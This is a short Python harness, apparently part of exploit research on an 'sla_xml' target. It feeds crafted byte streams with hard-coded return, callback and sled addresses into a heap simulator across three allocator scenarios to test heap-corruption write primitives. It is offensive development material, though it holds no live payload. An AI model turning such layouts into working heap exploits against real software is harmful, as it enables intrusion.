import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "exploits" / "sla_xml" / "sim"))
from heap_sim import *

RET = 0x40000674
CB  = 0x40090038
SENT = 0x40090190
BUF = 0x40328020
SLED = BUF + 0x200     # sled_addr di dalam stream

def stream(hdr_off, qwords_at_hdr, total=0x60, fill=SENT):
    b = bytearray(fill.to_bytes(8,'little') * (total//8))
    for i,q in enumerate(qwords_at_hdr):
        b[hdr_off+i*8:hdr_off+i*8+8] = q.to_bytes(8,'little')
    return bytes(b)

SCEN = {
  # A: buf+8 = free remainder node (hole > 0x18)
  "A_freerem": dict(
      free_nodes=[(BUF+8, 0x400), (0x40320000, 0x800)],
      allocs=[(0x40329000, 0x40328FF0, 0x100)],
      teardown_frees=[0x40329000],
  ),
  # B: buf+8 = alloc chunk hdr, di-free pas teardown
  "B_allocfree": dict(
      free_nodes=[(0x40320000, 0x800)],
      allocs=[(BUF+0x18, BUF+8, 0x80), (0x40329000, 0x40328FF0, 0x100)],
      teardown_frees=[BUF+0x18, 0x40329000],
  ),
  # C: buf+8 = alloc chunk, live (nggak di-free)
  "C_alloclive": dict(
      free_nodes=[(0x40320000, 0x800)],
      allocs=[(BUF+0x18, BUF+8, 0x80), (0x40329000, 0x40328FF0, 0x100)],
      teardown_frees=[0x40329000],
  ),
}

STREAMS = {
  "FILL":     stream(8, [SENT, SENT]),
  "modeA":    stream(8, [RET, CB]),
  "modeB":    stream(8, [0x40090028, RET]),
  "A_sled":   stream(8, [SLED, CB]),
  "B_sled":   stream(8, [0x40090028, SLED]),
  "A2_sled":  stream(8, [0x40090030, SLED]),   # write via prev+8
}

for sname, sc in SCEN.items():
    for tname, st in STREAMS.items():
        run(f"{sname}/{tname}", BUF, sc["free_nodes"], sc["allocs"],
            st, sc["teardown_frees"])
    print()
